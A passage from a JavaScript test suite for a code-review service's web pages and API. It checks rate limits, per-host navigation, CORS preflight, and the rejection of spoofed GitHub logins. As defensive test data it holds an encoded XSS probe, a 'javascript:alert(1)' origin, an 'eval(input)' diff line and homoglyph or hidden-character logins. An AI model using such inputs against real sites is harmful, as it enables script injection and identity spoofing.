    assert.equal(over.json.error, 'rate_limited');
  });
});

// ======================================================================================================================
// W74-RT-08: the fallback POST /pilot/v1/check/diff (no network) is limited before its body is read
// ======================================================================================================================
test('RT-08: without the network, POST /pilot/v1/check/diff answers 429 past 120 checks in ten minutes, before reading', async () => {
  await withServer(null, async port => {
    for (let i = 0; i < 120; i++) {
      const r = await req(port, 'POST', '/pilot/v1/check/diff', {body: {diff: SMALL_DIFF}});
      assert.equal(r.status, 200, `check ${i + 1}`);
    }
    const over = await req(port, 'POST', '/pilot/v1/check/diff', {body: {diff: SMALL_DIFF}});
    assert.equal(over.status, 429);
    assert.deepEqual(over.json, {error: 'rate_limited', message: 'Too many checks from this address; retry shortly.', retry_after_ms: 60_000});
    assert.equal(over.headers['access-control-allow-origin'], '*');
    assert.equal(over.headers['cache-control'], 'no-store');
    assert.equal(over.headers['retry-after'], '60');
    // A body past the reader's cap is refused by the limit, not read (it would be a 413).
    const big = await req(port, 'POST', '/pilot/v1/check/diff', {body: `{"diff":"${'x'.repeat(500_000)}"}`});
    assert.equal(big.status, 429);
    // The page and the card are not that budget.
    assert.equal((await req(port, 'GET', '/check', {host: 'gitbills.com'})).status, 200);
  });
});

// ======================================================================================================================
// W74-RT-09: GitBills' own nav and card on gitbills.com; zcash words forbidden there
// ======================================================================================================================
test('RT-09: GITBILLS_NAV holds GitBills\' own routes only (Wave 91\'s six: Home first, the install hub last)', () => {
  assert.deepEqual(GITBILLS_NAV, [['/', 'Home'], ['/triage', 'Triage'], ['/contributors', 'Standing'], ['/credit', 'Credit'], ['/docs', 'Docs'], ['/app', 'Install']]);
  assert.ok(Object.isFrozen(GITBILLS_NAV) && GITBILLS_NAV.every(Object.isFrozen));
  assert.equal(gitBillsNav('/docs'), ['<a href="/">Home</a>', '<a href="/triage">Triage</a>', '<a href="/contributors">Standing</a>',
    '<a href="/credit">Credit</a>', '<a href="/docs" aria-current="page">Docs</a>', '<a href="/app">Install</a>'].join(` ${cp(0xb7)} `));
  assert.doesNotMatch(gitBillsNav('/docs'), FORBIDDEN_RE);
  for (const valunOnly of ['/zcash', '/tab', '/coop', '/houses', '/circulate', '/tasks', '/bond', '/network', '/start']) {
    assert.ok(PRODUCT_NAV.some(([href]) => href === valunOnly), `${valunOnly} is a Valun page`);
    assert.ok(!GITBILLS_NAV.some(([href]) => href === valunOnly), `${valunOnly} is not in the GitBills nav`);
  }
  assert.equal((gitBillsNav('/docs').match(/aria-current/g) ?? []).length, 1);
  // /study (Evidence) left the nav in Wave 83 (the front door's footer links it): on its page no nav link is current.
  assert.equal((gitBillsNav('/study').match(/aria-current/g) ?? []).length, 0);
});

test('RT-09: /check and /study on gitbills.com wear the GitBills nav and card, on valun.tech Valun\'s, through every route', async () => {
  for (const [page, make] of [['/check', createCheckResponse], ['/study', createStudyResponse]]) {
    const gb = make('', {origin: 'https://gitbills.com', isGitBillsHost: true}).body;
    const vt = make('', {origin: 'https://valun.tech', isGitBillsHost: false}).body;
    assert.ok(gb.includes(`<nav aria-label="Main">${gitBillsNav(page)}</nav>`), `${page} gitbills.com`);
    assert.ok(vt.includes(`<nav aria-label="Main">${productNav(page)}</nav>`), `${page} valun.tech`);
    assert.doesNotMatch(gb, FORBIDDEN_RE, `${page}: no forbidden word anywhere on gitbills.com`);
    assert.doesNotMatch(gb, /\/zcash|Compute Co-op|>Houses<|>Bonded PRs<|>Micro-Tasks</, `${page}: no Valun nav item`);
    assert.ok(gb.includes('<meta property="og:image" content="https://gitbills.com/og/gitbills.png">'));
    assert.ok(vt.includes('<meta property="og:image" content="https://valun.tech/og.png">'), `${page}: Valun's own card on valun.tech`);
    assert.doesNotMatch(vt, /gitbills-gate-og\.png/);
  }
  const vtCheck = createCheckResponse('', {origin: 'https://valun.tech', isGitBillsHost: false}).body;
  assert.ok(vtCheck.includes('<meta property="og:image:alt" content="Valun: credit begins between two. Three agents clearing notes in a loop.">'));
  assert.doesNotMatch(vtCheck, /og:image:alt" content="GitBills/);

  // Served: the network's routes and the stateless fallback give each host its own nav.
  for (const cfg of [{}, null]) {
    await withServer(cfg, async port => {
      for (const page of ['/check', '/study']) {
        const gb = await req(port, 'GET', page, {host: 'gitbills.com'});
        assert.equal(gb.status, 200);
        assert.ok(gb.text.includes(gitBillsNav(page)), `${page} on gitbills.com (${cfg ? 'network' : 'fallback'})`);
        assert.doesNotMatch(gb.text, /zcash/i);
        const vt = await req(port, 'GET', page, {host: 'valun.tech'});
        assert.ok(vt.text.includes(productNav(page)), `${page} on valun.tech (${cfg ? 'network' : 'fallback'})`);
      }
    });
  }
});

test('RT-09: the gate page\'s scorecard drops an underwriter whose handle holds a zcash word, as it drops the other forbidden words', () => {
  const row = handle => ({underwriter_handle: handle, evidence_group: 'independent', vouch_count: 1, active_vouch_count: 1, merge_rate_pct: null,
    outcomes: {merged: 0, resolved: 0}, verified_default_rate_pct: null, circuit_breaker_status: 'active', vouch_capacity_multiplier: 1});
  const scorecard = {independent: {underwriters: [row('alice-rev'), row('zcash-fan'), row('shielded-pool'), row('zatoshi-dev'), row('wallet-guy')]},
    summary: {underwriter_count: 5, total_vouches: 5, total_merged: 0, total_resolved: 0, total_verified_slop_defaults: 0}};
  for (const isGitBillsHost of [true, false]) {
    const html = createGateResponse('', {isGitBillsHost, underwriterScorecard: scorecard}).body;
    assert.ok(html.includes('@alice-rev'));
    for (const hidden of ['zcash-fan', 'shielded-pool', 'zatoshi-dev', 'wallet-guy']) assert.ok(!html.includes(hidden), hidden);
  }
});

// ======================================================================================================================
// W74-RT-11: tracking parameters are ignored; an invalid /check link answers an HTML 400
// ======================================================================================================================
test('RT-11: /check ignores link-tracking parameters, and only those', () => {
  for (const q of ['fbclid=IwAR0abc', 'utm_source=newsletter', 'utm_source=hn&utm_medium=social&utm_campaign=launch&utm_content=a&utm_term=b',
    'gclid=Cj0KCQ', 'msclkid=abc', 'mc_cid=1&mc_eid=2', 'ref=hn', 'ref_src=twsrc%5Etfw', 's=20', 'fbclid=a&fbclid=b',
    `utm_${'a'.repeat(32)}=x`, 'utm_source=', 'ref=%3Cscript%3E']) {
    for (const isGitBillsHost of [true, false]) {
      const r = createCheckResponse(q, {isGitBillsHost, origin: isGitBillsHost ? 'https://gitbills.com' : 'https://valun.tech'});
      assert.equal(r.status, 200, q);
      assert.equal(r.payload.selected_preset, null, q);
      assert.ok(!r.body.includes('<script>'), q);
    }
  }
  const withPreset = createCheckResponse('preset=clean_tested_bugfix&ref=hn&utm_source=x');
  assert.equal(withPreset.payload.selected_preset, 'clean_tested_bugfix');
  assert.equal(createCheckResponse('format=json&fbclid=IwAR0abc').headers['Content-Type'], 'application/json; charset=utf-8');
  assert.equal(createCheckResponse(new URLSearchParams('fbclid=x&preset=ai_slop_claude_md')).payload.selected_preset, 'ai_slop_claude_md');
  assert.equal(createCheckResponse({utm_source: 'x', format: 'json'}).status, 200);
  // Look-alikes are not tracking parameters.
  for (const q of ['utm_=x', `utm_${'a'.repeat(33)}=x`, 'UTM_SOURCE=x', 'fbclid2=x', 'Ref=hn', 'utm-source=x', 'sref=x', 'mc_xid=1']) {
    assert.equal(createCheckResponse(q).status, 400, q);
    assert.throws(() => createCheckResponse(`${q}&format=json`), isInvalidQuery, q);
  }
});

test('RT-11: an invalid /check link answers a 400 page under the page\'s headers that echoes nothing; JSON keeps its 400', async () => {
  for (const isGitBillsHost of [true, false]) {
    const r = createCheckResponse('zqmarkerzq=%3Cscript%3Ealert(1)%3C%2Fscript%3E', {isGitBillsHost});
    assert.equal(r.status, 400);
    assert.equal(r.headers, CHECK_HEADERS);
    assert.equal(r.payload, null);
    assert.equal(r.error.code, 'invalid_query');
    const html = r.body;
    assert.ok(html.startsWith('<!doctype html>\n<html lang="en">'));
    assert.ok(html.includes(`<meta http-equiv="Content-Security-Policy" content="${CHECK_CSP.replace(/'/g, '&#39;')}">`));
    assert.ok(html.includes('<meta name="robots" content="noindex">'));
    assert.ok(html.includes('<h1 id="check-invalid-title">This Diff X-Ray link is not valid</h1>'));
    assert.ok(html.includes('href="/check"'));
    assert.ok(html.includes(`<nav aria-label="Main">${isGitBillsHost ? gitBillsNav('/check') : productNav('/check')}</nav>`));
    assert.ok(!html.includes('zqmarkerzq') && !html.includes('alert(1)'), 'nothing of the query');
    assert.doesNotMatch(html, /<script\b|<style\b|\sstyle\s*=|\son[a-z]+\s*=/i);
    assert.doesNotMatch(isGitBillsHost ? html : html.replace(productNav('/check'), ''), FORBIDDEN_RE);
    assert.equal(privateHit(html), null);
  }
  assert.throws(() => createCheckResponse('format=json&bogus=1'), isInvalidQuery);
  assert.throws(() => createCheckResponse('bogus=1', {format: 'json'}), isInvalidQuery);
  // An invalid origin or format option is the server's own error: it still throws.
  assert.throws(() => createCheckResponse('', {origin: 'javascript:alert(1)'}), isInvalidQuery);
  assert.throws(() => createCheckResponse('', {format: 'xml'}), isInvalidQuery);

  // Served, through the network's route and the fallback.
  for (const cfg of [{}, null]) {
    await withServer(cfg, async port => {
      const page = await req(port, 'GET', '/check?bogus=1', {host: 'gitbills.com'});
      assert.equal(page.status, 400);
      assert.match(page.headers['content-type'], /^text\/html/);
      assert.equal(page.headers['content-security-policy'], CHECK_CSP);
      assert.ok(page.text.includes('This Diff X-Ray link is not valid'));
      const json = await req(port, 'GET', '/check?format=json&bogus=1', {host: 'gitbills.com'});
      assert.equal(json.status, 400);
      assert.equal(json.json.error, 'invalid_query');
      const shared = await req(port, 'GET', '/check?fbclid=IwAR0abc&utm_source=x', {host: 'valun.tech'});
      assert.equal(shared.status, 200);
    });
  }
});

// ======================================================================================================================
// W74-RT-16: with a VOUCHED.td list, pr_author is the login the result reports
// ======================================================================================================================
test('RT-16: with vouched_td, a pr_author holding a hidden, control or other dropped character is refused, never stripped', async () => {
  const list = 'alice\n-mallory spam\n';
  const gate = pr_author => evaluateUnifiedPrGate(null, {...GATE_BASE, author_association: 'OWNER', pr_author, vouched_td: list});
  const hidden = [ZWSP, RLO, cp(0x2060), cp(0xe0041), '\n', '\t', cp(0xad), cp(0xfeff), cp(0x34f), cp(0x2028), cp(0x3164), cp(0x180e),
    cp(0x200d), cp(0x61c), cp(0xfe0f), cp(0x0)];
  for (const c of hidden) {
    for (const login of [`mal${c}lory`, `${c}mallory`, `mallory${c}`]) {
      assert.throws(() => gate(login), err => isGateError(err) && /hidden or control/.test(err.message), JSON.stringify(login));
    }
  }
  for (const login of ['mal lory', 'mal.lory', `m${cp(0x430)}llory`, '@@mallory', `mal${NBSP}lory`, 'mallory!', 'mallory[bot]x', 'a'.repeat(40),
    'mal/lory', `${cp(0xff4d)}allory`]) {
    assert.throws(() => gate(login), err => isGateError(err) && /GitHub login/.test(err.message), JSON.stringify(login));
  }
  // GitHub logins as GitHub writes them still evaluate; the denounced one is rejected, as before.
  assert.equal(gate('mallory').decision, 'reject_denounced_author');
  for (const login of ['Mallory', '@mallory', ' mallory ']) assert.equal(gate(login).decision, 'reject_denounced_author', login);
  assert.equal(gate('mallory').pr_author, 'mallory');
  assert.equal(gate('alice').vouch_td_status, 'vouched');
  for (const login of ['dependabot[bot]', 'alice_dev', 'a'.repeat(39), 'bob', '', '   ']) {
    assert.equal(gate(login).vouch_td_status, 'unlisted', JSON.stringify(login));
  }
  assert.equal(evaluateUnifiedPrGate(null, {...GATE_BASE, pr_author: 42, vouched_td: list}).vouch_td_status, 'unlisted');
  // Without a list, pr_author is read as it always was (no list, nothing to mismatch).
  const noList = evaluateUnifiedPrGate(null, {...GATE_BASE, pr_author: `mal${ZWSP}lory`});
  assert.equal(noList.pr_author, 'mallory');
  assert.equal(noList.vouch_td_status, undefined);

  await withServer({}, async port => {
    const r = await req(port, 'POST', '/pilot/v1/gate/evaluate', {body: {...GATE_BASE, pr_author: `mal${ZWSP}lory`, vouched_td: list}});
    assert.equal(r.status, 400);
    assert.equal(r.json.error, 'invalid_gate_request');
    assert.equal(r.headers['access-control-allow-origin'], '*');
  });
});

// ======================================================================================================================
// W74-RT-17: the /check copy
// ======================================================================================================================
test('RT-17: /check promises a typical PR under 1 ms, not every diff', () => {
  for (const isGitBillsHost of [true, false]) {
    const text = words(createCheckResponse('', {isGitBillsHost}).body);
    assert.ok(text.includes(`Zero checkout ${cp(0xb7)} Typical PR: under 1 ms.`));
    assert.ok(!text.includes('Runs in <1ms') && !text.includes('Runs in'));
    assert.ok(text.includes('the largest allowed diff a few'), 'the sentence after it still bounds the largest diff');
  }
});

// ======================================================================================================================
// W74-RT-19: the VOUCHED.td fold reads any whitespace run between the dash and the login
// ======================================================================================================================
test('RT-19: a denouncement after a whitespace run longer than the fold cap still denounces, in bounded time', () => {
  for (const [line, why] of [
    [`-${NBSP.repeat(70_000)}mallory`, 'the audit\'s case'],
    [`-${IDEO_SPACE.repeat(70_000)}@mallory`, 'ideographic spaces and an @'],
    [`${EN_DASH}${NBSP.repeat(66_000)}mallory reason`, 'an en dash'],
    [`-${ZWSP.repeat(40_000)}${NBSP.repeat(40_000)}mallory`, 'zero-width characters, then spaces'],
    [`  -${' '.repeat(100_000)}mallory`, 'plain spaces past the cap'],
  ]) {
    const started = performance.now();
    const parsed = parseVouchedTd(`alice\n${line}\n`);
    const ms = performance.now() - started;
    assert.deepEqual(parsed.denounced, ['mallory'], why);
    assert.deepEqual(parsed.vouched, ['alice'], why);
    assert.equal(parsed.truncated, false, why);
    assert.equal(lookupVouchedTd(parsed, 'mallory'), 'denounced', why);
    assert.ok(ms < 1000, `${why}: ${ms.toFixed(1)} ms`);
  }
  const owner = evaluateUnifiedPrGate(null, {...GATE_BASE, pr_author: 'mallory', author_association: 'OWNER', vouched_td: `-${NBSP.repeat(70_000)}mallory\n`});
  assert.equal(owner.decision, 'reject_denounced_author');
  // The fold only takes trust away: a long run never makes a vouch, and a login cut at the fold window never denounces.
  assert.deepEqual(parseVouchedTd(`${NBSP.repeat(70_000)}alice\n`).vouched, []);
  assert.deepEqual(parseVouchedTd(`-${'m'.repeat(70_000)}\n`).denounced, []);
  assert.deepEqual(parseVouchedTd(`-${'a'.repeat(254)}b\n`).denounced, [], 'a 255-character handle is no login, cut or not');
});

test('RT-19: the fold keeps every earlier result: the audit\'s server-side parity vectors read as before', () => {
  for (const [text, vouched, denounced] of [
    ['-mallory\tspam bot\nalice\n', ['alice'], ['mallory']],
    ['- mallory\n', [], ['mallory']],
    ['-@mallory\n', [], ['mallory']],
    [`${EN_DASH}mallory\n${cp(0x2212)}eve\n${cp(0xff0d)}bob\n`, [], ['bob', 'eve', 'mallory']],
    [`-mal${ZWSP}lory\n`, [], ['mallory']],
    [`-m${cp(0x430)}llory\n-${cp(0xff4d)}allory\n`, [], ['mallory']],
    ['alice\r-mallory\r', ['alice'], ['mallory']],
    [`alice trusted${cp(0x2028)}-mallory\n`, ['alice'], ['mallory']],
    [`-mallory${NBSP}spam\n`, [], ['mallory']],
    [`alice${cp(0xfeff)}\n`, [], []],
    [`${IDEO_SPACE}alice\n`, [], []],
    [`${IDEO_SPACE}-mallory\n`, [], ['mallory']],
    ['alice\nalice\n-alice\n', [], ['alice']],
  ]) {
    const r = parseVouchedTd(text);
    assert.deepEqual([r.vouched, r.denounced], [vouched, denounced], JSON.stringify(text));
  }
});

// ======================================================================================================================
// W74-RT-20: Diff X-Ray marks the fillers vouch-td.mjs treats as unsafe
// ======================================================================================================================
test('RT-20: Diff X-Ray shows the combining grapheme joiner and the Hangul and Khmer fillers in paths as visible marks', () => {
  for (const code of [0x34f, 0x115f, 0x1160, 0x17b4, 0x17b5, 0x3164, 0xffa0]) {
    const mark = `[U+${code.toString(16).toUpperCase().padStart(4, '0')}]`;
    const file = `src/ad${cp(code)}min.js`;
    const diff = [`diff --git a/${file} b/${file}`, `--- a/${file}`, `+++ b/${file}`, '@@ -0,0 +1 @@', '+const out = eval(input);'].join('\n') + '\n';
    const r = evaluateDiffPlayground({diff});
    assert.equal(r.security.signals[0]?.file, `src/ad${mark}min.js`, mark);
    assert.ok(!JSON.stringify(r).includes(cp(code)), `${mark}: never raw`);
    const workflow = `.github/workflows/c${cp(code)}i.yml`;
    const sensitive = evaluateDiffPlayground({diff: [`diff --git a/${workflow} b/${workflow}`, `--- a/${workflow}`, `+++ b/${workflow}`,
      '@@ -0,0 +1 @@', '+name: ci'].join('\n') + '\n'});
    assert.deepEqual(sensitive.audit.sensitive_paths, [`.github/workflows/c${mark}i.yml`], mark);
  }
});

// ======================================================================================================================
// W74-RT-22: the CORS preflight of the public POST tools
// ======================================================================================================================
test('RT-22: OPTIONS answers 204 with the preflight headers for /check/diff and /gate/evaluate, and a JSON POST then works', async () => {
  const preflight = {Origin: 'https://example.org', 'Access-Control-Request-Method': 'POST', 'Access-Control-Request-Headers': 'content-type'};
  const want = {'access-control-allow-origin': '*', 'access-control-allow-methods': 'POST, OPTIONS',
    'access-control-allow-headers': 'Content-Type', 'access-control-max-age': '600'};
  const assertPreflight = (r, label) => {
    assert.equal(r.status, 204, label);
    for (const [k, v] of Object.entries(want)) assert.equal(r.headers[k], v, `${label}: ${k}`);
    assert.equal(r.headers['access-control-allow-credentials'], undefined, `${label}: never credentials`);
    assert.equal(r.text, '', label);
  };
  await withServer({}, async port => {
    assertPreflight(await req(port, 'OPTIONS', '/pilot/v1/check/diff', {headers: preflight}), 'network /check/diff');
    assertPreflight(await req(port, 'OPTIONS', '/pilot/v1/gate/evaluate', {headers: preflight}), 'network /gate/evaluate');
    const post = await req(port, 'POST', '/pilot/v1/gate/evaluate', {headers: {Origin: 'https://example.org'}, body: GATE_BASE});
    assert.equal(post.status, 200);
    assert.equal(post.headers['access-control-allow-origin'], '*');
    // Only those two: another public tool's OPTIONS is not answered as a preflight.
    const other = await req(port, 'OPTIONS', '/pilot/v1/gate/scan-repo', {headers: preflight});
    assert.notEqual(other.status, 204);
    assert.equal(other.headers['access-control-allow-methods'], undefined);
  });
  await withServer(null, async port => {
    assertPreflight(await req(port, 'OPTIONS', '/pilot/v1/check/diff', {headers: preflight}), 'fallback /check/diff');
    const post = await req(port, 'POST', '/pilot/v1/check/diff', {headers: {Origin: 'https://example.org'}, body: {diff: SMALL_DIFF}});
    assert.equal(post.status, 200);
    assert.equal(post.headers['access-control-allow-origin'], '*');
    // Without the network there is no /gate/evaluate, so no preflight promises one.
    assert.equal((await req(port, 'OPTIONS', '/pilot/v1/gate/evaluate', {headers: preflight})).status, 404);
  });
});

test('this file holds no private word and no raw special character', () => {
  const own = fs.readFileSync(new URL(import.meta.url), 'utf8');
  assert.equal(privateHit(own), null);
  assert.match(own, /^[\x09\x0a\x20-\x7e]*$/, 'plain ASCII');
});
